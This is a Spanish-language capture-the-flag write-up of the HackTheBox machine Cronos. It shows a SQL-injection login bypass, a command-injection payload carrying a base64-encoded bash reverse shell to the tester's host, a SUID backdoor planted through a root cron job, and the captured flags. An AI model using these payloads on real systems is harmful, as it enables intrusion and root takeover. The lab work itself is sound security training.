+++ 
draft = false
date = 2026-12-11T02:45:00Z
title = "Cronos Machine - HackTheBox"
kind = "machine"
os = "Linux"
difficulty = "Medium"
description = "Writeup de Cronos (HTB, Medium): resolución DNS inversa y fuzzing de subdominios, bypass de login con SQLi, Command Injection sobre una herramienta web y escalada abusando de un artisan de Laravel ejecutado por cron como root."
slug = ""
authors = []
tags = ["SQLi", "CommandInjection", "Laravel", "PHP", "DNS"]
categories = []
externalLink = ""
series = []
+++

# Introducción

**Cronos** es una máquina Linux de HackTheBox de dificultad **Medium**. El punto de entrada parte de un servicio `DNS` expuesto, que mediante una resolución inversa permite descubrir el dominio `cronos.htb` y, a partir de él, enumerar mediante fuzzing los subdominios `admin` y `www`. El subdominio `admin.cronos.htb` aloja un panel de login vulnerable a inyección SQL (`SQLi`), lo que permite saltarse la autenticación. Ya dentro, una herramienta web (_Net Tool v0.1_) que ejecuta `traceroute` resulta vulnerable a **Command Injection**, con la que se obtiene una reverse shell como `www-data`. Para la escalada de privilegios se identifica, mediante `pspy`, una tarea `cron` que ejecuta el `artisan` de Laravel (`/var/www/laravel/artisan`) como `root`; dado que ese archivo es propiedad de `www-data`, se modifica para asignar el bit `SUID` a `/bin/bash` y así obtener una shell con privilegios de `root`.

# Enumeración Nmap

Se realiza un escaneo de puertos abiertos:

```bash
sudo nmap -p- --open -sS --max-rate 2000 -n -Pn 10.129.227.211 -oG allPorts
```

El resultado del escaneo revela 3 puertos abiertos, correspondientes al 22, 53 y 80. A continuación se realiza un escaneo de versiones y servicios sobre los puertos:

```bash
nmap -p22,53,80 -sCV 10.129.227.211 -oN portServices
```

```bash
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-10 20:57 -0500
Nmap scan report for 10.129.227.211
Host is up (0.15s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.1 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 18:b9:73:82:6f:26:c7:78:8f:1b:39:88:d8:02:ce:e8 (RSA)
|   256 1a:e6:06:a6:05:0b:bb:41:92:b0:28:bf:7f:e5:96:3b (ECDSA)
|_  256 1a:0e:e7:ba:00:cc:02:01:04:cd:a3:a9:3f:5e:22:20 (ED25519)
53/tcp open  domain  ISC BIND 9.10.3-P4 (Ubuntu Linux)
| dns-nsid: 
|_  bind.version: 9.10.3-P4-Ubuntu
80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-title: Apache2 Ubuntu Default Page: It works
|_http-server-header: Apache/2.4.18 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 16.71 seconds
```

Del resultado vemos que está corriendo un servicio `DNS`, por lo cual podemos consultarlo para descubrir nombres de dominio y ampliar la superficie de ataque.

# Enumeración DNS

Como no tenemos aún ningún nombre de dominio, podemos utilizar la herramienta `dig` para realizar una resolución inversa (consulta `PTR`):

```bash
dig -x 10.129.227.211 @10.129.227.211

; <<>> DiG 9.20.26-1-Debian <<>> -x 10.129.227.211 @10.129.227.211
;; global options: +cmd
;; Got answer:
;; ->>HEADER<<- opcode: QUERY, status: NOERROR, id: 33747
;; flags: qr aa rd ra; QUERY: 1, ANSWER: 1, AUTHORITY: 1, ADDITIONAL: 2

;; OPT PSEUDOSECTION:
; EDNS: version: 0, flags:; udp: 4096
;; QUESTION SECTION:
;211.227.129.10.in-addr.arpa.   IN      PTR

;; ANSWER SECTION:
211.227.129.10.in-addr.arpa. 604800 IN  PTR     ns1.cronos.htb.

;; AUTHORITY SECTION:
129.10.in-addr.arpa.    604800  IN      NS      ns1.cronos.htb.

;; ADDITIONAL SECTION:
ns1.cronos.htb.         604800  IN      A       10.10.10.13

;; Query time: 159 msec
;; SERVER: 10.129.227.211#53(10.129.227.211) (UDP)
;; WHEN: Thu Dec 10 21:00:02 EST 2026
;; MSG SIZE  rcvd: 114
```

Encontramos el nombre de dominio `cronos.htb`, además del subdominio `ns1.cronos.htb`, por lo cual los agregamos a nuestro `/etc/hosts`:

```bash
cat /etc/hosts | tail -n 1
10.129.227.211  cronos.htb ns1.cronos.htb
```

Con el nombre de dominio, ahora podemos realizar un fuzzing para encontrar otros subdominios, con el siguiente comando:

```bash
ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -u http://cronos.htb/ -H "Host: FUZZ.cronos.htb" -fs 11439

________________________________________________

 :: Method           : GET
 :: URL              : http://cronos.htb/
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt
 :: Header           : Host: FUZZ.cronos.htb
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
 :: Filter           : Response size: 11439
________________________________________________

admin                   [Status: 200, Size: 1547, Words: 525, Lines: 57, Duration: 159ms]
www                     [Status: 200, Size: 2319, Words: 990, Lines: 86, Duration: 2717ms]
:: Progress: [4989/4989] :: Job [1/1] :: 258 req/sec :: Duration: [0:00:23] :: Errors: 0 ::
```

Donde encontramos los subdominios `admin` y `www`, por lo cual los agregamos nuevamente al `/etc/hosts`:

```bash
cat /etc/hosts | tail -n 1
10.129.227.211  cronos.htb ns1.cronos.htb admin.cronos.htb www.cronos.htb
```

# Enumeración HTTP

Para profundizar el análisis utilizaremos `whatweb`, de la siguiente forma:

```bash
whatweb http://ns1.cronos.htb
http://ns1.cronos.htb [200 OK] Apache[2.4.18], Country[RESERVED][ZZ], HTTPServer[Ubuntu Linux][Apache/2.4.18 (Ubuntu)], IP[10.129.227.211], Title[Apache2 Ubuntu Default Page: It works]
```

```bash
whatweb http://admin.cronos.htb
http://admin.cronos.htb [200 OK] Apache[2.4.18], Cookies[PHPSESSID], Country[RESERVED][ZZ], HTTPServer[Ubuntu Linux][Apache/2.4.18 (Ubuntu)], IP[10.129.227.211], Title[Login Page]
```

```bash
whatweb http://www.cronos.htb
http://www.cronos.htb [200 OK] Apache[2.4.18], Cookies[XSRF-TOKEN,laravel_session], Country[RESERVED][ZZ], HTML5, HTTPServer[Ubuntu Linux][Apache/2.4.18 (Ubuntu)], HttpOnly[laravel_session], IP[10.129.227.211], Laravel, Title[Cronos], X-UA-Compatible[IE=edge]
```

En el resultado identificamos que la web usa `Laravel`, por lo cual podemos suponer que el lenguaje que corre por detrás es `PHP`; además vemos la cookie `PHPSESSID`, lo cual reafirma la suposición.

# Bypass de Login mediante SQLi

Si vamos al subdominio `admin.cronos.htb` nos encontramos con una página de `login`.

<img alt="Captura de Cronos Machine: Bypass de Login mediante SQLi" width="1246" height="627" decoding="async" src="/images/Pasted image 20261210231557.png">

Como no contamos con credenciales válidas, probamos algunas credenciales comunes, pero sin éxito, por lo cual intentamos realizar un bypass mediante `SQLi` con el siguiente payload:

```bash
username=admin' -- -&password=admin' -- -
```

<img alt="Captura de Cronos Machine: Bypass de Login mediante SQLi" width="1212" height="533" loading="lazy" decoding="async" src="/images/Pasted image 20261210232025.png">

Tras ello se nos redirige a `/welcome.php`, donde encontramos una herramienta llamada `Net Tool v0.1`.

<img alt="Captura de Cronos Machine: Bypass de Login mediante SQLi" width="708" height="326" loading="lazy" decoding="async" src="/images/Pasted image 20261210232409.png">

# Command Injection

Vemos que la herramienta ejecuta `traceroute` sobre una IP de destino que nosotros indicamos. Si interceptamos la petición con `Burp Suite`, tenemos lo siguiente:

```http
POST /welcome.php HTTP/1.1
Host: admin.cronos.htb
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Content-Type: application/x-www-form-urlencoded
Content-Length: 31
Origin: http://admin.cronos.htb
Connection: keep-alive
Referer: http://admin.cronos.htb/welcome.php
Cookie: PHPSESSID=ck5jf8jf5e7tf2uqdovsabv0s4
Upgrade-Insecure-Requests: 1
Priority: u=0, i

command=traceroute&host=8.8.8.8
```

Podemos intentar realizar un `command injection`; para ello insertamos el siguiente payload:

```bash
command=id;traceroute&host=8.8.8.8
```

Obteniendo como resultado que el comando se interpreta y su salida se refleja en la web:

```html
</form>
			uid=33(www-data) gid=33(www-data) groups=33(www-data)<br>
		      <p><a href = "logout.php">Sign Out
```

Ahora, para obtener una `reverse shell`, podemos utilizar la herramienta `penelope`, de la siguiente forma:

```bash
penelope -p 2222
```

Luego enviamos la reverse shell a través del `command injection`, como se muestra a continuación:

```bash
command=printf+KGJhc2ggPiYgL2Rldi90Y3AvMTAuMTAuMTQuMTg3LzIyMjIgMD4mMSkgJg==|base64+-d|bash;traceroute&host=8.8.8.8
```

Y recibimos la consola interactiva:

```bash
➤  🏠 Main Menu (m) 💀 Payloads (p) 🔄 Clear (Ctrl-L) 🚫 Quit (q/Ctrl-C)
[+] [New Reverse Shell] => cronos 10.129.227.211 Linux-x86_64 👤 www-data(33) 😍️ Session ID <1>
[+] ⭐ Agent deployed via /usr/bin/python3
[+] Interacting with session [1] • PTY • Menu key F12 ⇐
[+] Session log: /home/celero0/.penelope/sessions/cronos~10.129.227.211-Linux-x86_64/2026_12_10-21_30_17-492-www-data(33).log
───────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
www-data@cronos:/var/www/admin$
```

Con la consola podemos leer el `user.txt`:

```bash
www-data@cronos:/var/www/admin$ cat /home/noulis/user.txt 
19c50ab8e68cf30194df32a44adaf6ab
```

# Escalada de privilegios

Al realizar la enumeración del sistema, buscamos qué scripts se ejecutan de forma periódica, por lo cual utilizaremos la herramienta `pspy` desde `penelope`.

Primero vamos a un directorio con permisos de escritura, por ejemplo `/tmp`:

```bash
cd /tmp
```

Para cargar los módulos de `penelope`, primero pulsamos `F12` y, dentro del menú, con `modules` listamos los disponibles. Utilizaremos el siguiente comando:

```bash
run upload_privesc_scripts pspy
[•] ⤓ Downloading URL: https://github.com/DominicBreuker/pspy/releases/latest/download/pspy64
 ⤷ [########################################] 100% (3.0 MBytes/3.0 MBytes) | Elapsed 0:00:00
[•] ⇥ Uploading to /tmp
 ⤷ [########################################] 100% (3.0 MBytes/3.0 MBytes) | Elapsed 0:00:00
[+] Uploaded /tmp/pspy64
```

Ahora podemos correr `pspy`, como se muestra:

```bash
sessions 1
./pspy
2026/12/11 04:39:09 CMD: UID=0     PID=1      | /sbin/init 
2026/12/11 04:40:01 CMD: UID=0     PID=2160   | /bin/sh -c php /var/www/laravel/artisan schedule:run >> /dev/null 2>&1 
2026/12/11 04:40:01 CMD: UID=0     PID=2159   | /bin/sh -c php /var/www/laravel/artisan schedule:run >> /dev/null 2>&1 
2026/12/11 04:40:01 CMD: UID=0     PID=2158   | /usr/sbin/CRON -f 
2026/12/11 04:40:01 CMD: UID=0     PID=2163   | grep columns 
2026/12/11 04:40:01 CMD: UID=0     PID=2162   | sh -c stty -a | grep columns 
2026/12/11 04:40:01 CMD: UID=0     PID=2161   | sh -c stty -a | grep columns 
```

Vemos que se ejecuta el script `/var/www/laravel/artisan` como el usuario privilegiado `root`.

Por lo cual comprobamos si tenemos permisos para modificar el archivo; en ese caso podríamos conseguir ejecución de comandos como el usuario `root`.

Para ello hacemos el siguiente comando:

```bash
www-data@cronos:/tmp$ ls -la /var/www/laravel/artisan
-rwxr-xr-x 1 www-data www-data 1646 Apr  9  2017 /var/www/laravel/artisan
```

Vemos que somos propietarios del script `artisan`, por lo cual podemos agregar el siguiente payload para ejecutar un comando a nivel de sistema:

```php
<?php
system('comando');
?>
```

Con esto podemos asignarle el bit `SUID` a `/bin/bash`, y así poder obtener acceso como `root`.

```php
#!/usr/bin/env php
<?php
system('chmod u+s /bin/bash');
/*
|--------------------------------------------------------------------------
| Register The Auto Loader
|--------------------------------------------------------------------------
|
| Composer provides a convenient, automatically generated class loader
| for our application. We just need to utilize it! We'll require it
| into the script here so that we do not have to worry about the
| loading of any our classes "manually". Feels great to relax.
|
*/

require __DIR__.'/bootstrap/autoload.php';

$app = require_once __DIR__.'/bootstrap/app.php';
...
```

Ahora, si esperamos un tiempo a que se ejecute la tarea programada, vemos que `/bin/bash` tiene el bit `SUID` activo:

```bash
www-data@cronos:/tmp$ ls -la /bin/bash
-rwsr-xr-x 1 root root 1037528 Jun 24  2016 /bin/bash
```

Por lo cual con el siguiente comando ya tenemos acceso privilegiado y podemos leer la `root.txt`:

```bash
www-data@cronos:/tmp$ bash -p
bash-4.3# id
uid=33(www-data) gid=33(www-data) euid=0(root) groups=33(www-data)
bash-4.3# cat /root/root.txt  
4d20016e515f99f052ddabbbabb0e688
```

# Conclusión

En **Cronos**, el vector de entrada no está en el servidor web por defecto, sino en el servicio `DNS` expuesto: una resolución inversa con `dig` revela el dominio `cronos.htb`, y a partir de él un fuzzing de subdominios con `ffuf` descubre `admin.cronos.htb`, que aloja un panel de login vulnerable a inyección SQL. Con un payload de `SQLi` se evade la autenticación y se accede a una herramienta web (_Net Tool v0.1_) que ejecuta `traceroute` sin sanitizar la entrada, lo que permite explotar un **Command Injection** y obtener una reverse shell como `www-data`.

Para la escalada a `root`, el análisis de procesos con `pspy` revela una tarea `cron` que ejecuta el `artisan` de Laravel (`/var/www/laravel/artisan`) como `root`. Dado que ese archivo es propiedad de `www-data`, se modifica para asignar el bit `SUID` a `/bin/bash`, obteniendo así una shell con privilegios de `root`.

En resumen, la máquina pone a prueba la enumeración de servicios DNS para ampliar la superficie de ataque, la explotación de inyección SQL para saltarse controles de autenticación, la inyección de comandos sobre una aplicación web que confía en la entrada del usuario, y el abuso de una tarea programada que ejecuta como `root` un archivo modificable por un usuario sin privilegios.
